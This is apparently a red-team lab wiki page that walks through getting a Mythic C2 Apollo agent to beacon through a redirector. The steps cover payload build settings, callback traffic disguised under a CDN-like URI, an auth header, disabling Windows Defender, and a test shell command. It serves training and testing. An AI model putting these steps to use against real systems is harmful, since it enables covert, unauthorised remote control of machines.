<!-- markdownlint-disable MD041 MD060 MD033 MD040 -->

# 📡 Mythic C2

> Get an initial Apollo beacon back to Mythic through the redirector and confirm the lab is wired correctly end-to-end.

**On this page:** verify pre-installed profiles · access the Mythic UI · generate Apollo agent · deploy on Windows operator · confirm callback flow through the redirector.

| At a glance |  |
|--|--|
| **Style** | Modular, multi-operator, web-driven |
| **Web UI** | `https://mythic:7443` from the Windows operator workstation |
| **URI prefix** | `/cdn/media/stream/` (stripped before forward to Mythic) |
| **Default agent** | Apollo (.NET, Windows) |
| **Time to first beacon** | ~5 minutes once you reach this page |
| **Full docs** | [official Mythic docs](https://docs.mythic-c2.net) |

> [!NOTE]
> About Mythic: a collaborative C2 framework with a modern web GUI. Modular architecture where agents (called "payloads") and communication profiles install separately as Docker containers. Built-in task manager, file browser, and credential storage. Well suited for multi-operator engagements.

---

## Step 1: Verify Pre-Installed Profiles and Agents

The HTTP C2 profile and Apollo agent are installed automatically by the setup script. Verify before proceeding:

```bash
cd /opt/Mythic
sudo ./mythic-cli status
```

Look for `apollo` and `http` under **Installed Services**. Both should show `running`.

If either is missing, install manually:

```bash
cd /opt/Mythic
sudo ./mythic-cli install github https://github.com/MythicC2Profiles/http
sudo ./mythic-cli install github https://github.com/MythicAgents/apollo

# Restart to load new components
sudo ./mythic-cli stop
sleep 10
sudo ./mythic-cli start
```

**Checkpoint:** `apollo` and `http` both running under Installed Services.

> **[IMAGE PLACEHOLDER]** — Screenshot of `mythic-cli status` output showing both `apollo` and `http` containers in the running state. Confirms baseline before generating an agent.

---

## Step 2: Verify HTTP C2 Profile Is Running

Access the Mythic UI from the Windows operator workstation via Guacamole RDP:

```
https://mythic:7443
```

- **Login:** `mythic_admin`
- **Password:** retrieve with `sudo cat /opt/Mythic/.env | grep MYTHIC_ADMIN_PASSWORD` on the Mythic server

In the UI: **Installed Services > C2 tab**. The `http` profile should show:

- **Container Status:** Online
- **C2 Server Status:** Accepting Connections

If it shows **Stopped**, click **Start Profile**.

**Checkpoint:** C2 Server Status shows "Accepting Connections".

> **[IMAGE PLACEHOLDER]** — Screenshot of the Mythic UI Installed Services > C2 tab showing the `http` profile with "Accepting Connections" status. Caption: "Listener active and ready for callbacks."

---

## Step 3: Generate Agent

Navigate to **Create Payload** in the left sidebar. The wizard has five steps:

**Step 3.1: Select Target OS** — Windows

**Step 3.2: Configure Payload** — Select **Apollo** with these build parameters:

| Build Parameter | Value |
| --------------- | ----- |
| Output Format | `WinExe` (Windows Executable) |

**Step 3.3: Select Commands** — Select all, or at minimum: `shell`, `download`, `upload`, `screenshot`.

**Step 3.4: Select C2 Profiles** — In the dropdown, select **http** and click **+ INCLUDE PROFILE**. Configure:

| Field | Value |
| ----- | ----- |
| `callback_host` | `https://yourdomain.tld` (domain mode) or `https://<REDIR_PUBLIC_IP>` (closed/IP-only) |
| `callback_port` | `443` |
| `callback_interval` | `10` |
| `callback_jitter` | `20` |
| `post_uri` | `cdn/media/stream/update` (no leading `/`) |
| `headers` | Add row. KEY: `X-Request-ID`, VALUE: `<token from terraform output deployment_info>` |
| `encrypted_exchange_check` | Leave enabled (default) |

**Step 3.5: Build** — Click **Next**, name the payload (e.g. `apollo-training`), then **Create Payload**.

Wait 30-60 seconds. A popup notifies when done. Go to **Payloads** and click the green download icon.

**Checkpoint:** Agent `.exe` downloaded.

> **[GIF PLACEHOLDER]** — Screen recording of the Create Payload wizard from Step 1 (target OS) through Step 5 (Create Payload click), with the popup confirming build completion. ~30 seconds.

---

## Step 4: Initial Beacon

The Mythic UI runs in the **Windows workstation browser**, so `apollo.exe` is already on the Windows workstation. Open `C:\Users\Administrator\Downloads\` in File Explorer and double-click `apollo.exe`.

<details>
<summary>Extracting the agent to your host machine (optional)</summary>

Apollo agents are unobfuscated by default. To copy the binary to your host:

1. On the Windows workstation, navigate to `C:\Users\Administrator\Downloads\`. Right-click `apollo.exe` > **Compress to ZIP file**.
2. Open **This PC** > **GuacShare on Guacamole RDP** > **Download**. Copy `apollo.zip` into it.
3. In Guacamole, press `Ctrl+Alt+Shift`, click **Devices**, click `apollo.zip` to download to your host.

> [!WARNING]
> Windows Defender and most AV will flag unobfuscated C2 agents on download or execution. Disable real-time protection or add an exclusion before downloading `apollo.zip`. Any target environment will need similar treatment unless you are explicitly practicing AV evasion.

</details>

In the Mythic UI, click the **phone icon** (top nav) to open **Active Callbacks**. A new row should appear within ~10 seconds showing `WIN-OPERATOR`, the administrator user, and the private IP.

**Checkpoint:** Callback row appears in Active Callbacks.

> **[IMAGE PLACEHOLDER]** — Screenshot of the Mythic Active Callbacks table showing a fresh `WIN-OPERATOR` row, low-integrity (blue) callback ID button, and the private IP populated. The "first beacon" image.

---

## Step 5: Test the Session

In the Active Callbacks table, click the callback's **ID button** (blue = low integrity, red = high) to open the tasking pane below.

Issue a test command:

```
shell whoami
```

**Expected output:** `win-operator\administrator`

Verify redirector traffic on the redirector via SSH:

```bash
sudo tail -f /var/log/apache2/redirector-ssl-access.log
```

Look for regular GET/POST requests to `/cdn/media/stream/status` and `/cdn/media/stream/update`.

**Checkpoint:** C2 traffic flowing through redirector to Mythic.

> **[GIF PLACEHOLDER]** — Split-pane terminal recording: Mythic UI on the left running `shell whoami`, redirector access log on the right showing the matching POST request to `/cdn/media/stream/update`. ~15 seconds. Demonstrates the full callback path.

---

## See Also

- [[Apache-Redirector]] — redirector configuration and three-layer security model
- [[Sliver-C2]], [[Havoc-C2]] — equivalent setups for the other C2 frameworks
- [[Troubleshooting]] — when callbacks don't arrive
